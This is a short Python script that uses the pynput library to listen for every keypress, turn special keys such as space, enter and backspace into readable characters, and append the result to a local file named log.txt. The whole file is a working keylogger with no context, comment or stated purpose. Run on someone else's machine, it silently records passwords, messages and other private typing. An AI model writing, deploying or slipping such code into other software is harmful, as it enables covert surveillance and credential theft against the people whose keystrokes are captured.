from pynput.keyboard import Listener


def capture(key):
    
    data=str(key)
    
    data=data.replace("'","")
    data=data.replace("Key.space"," ")
    data=data.replace("Key.enter","\n")
    data=data.replace("Key.shift_r","")
    data=data.replace("Key.shift","")
    data=data.replace("Key.ctrl_l","")
    data=data.replace("Key.ctrl_r","")
    data=data.replace("Key.backspace","_")
    data=data.replace("Key.cmd","~")



    with open("log.txt",'a') as f:
        f.write(data)


with Listener(on_press=capture) as l:
    l.join()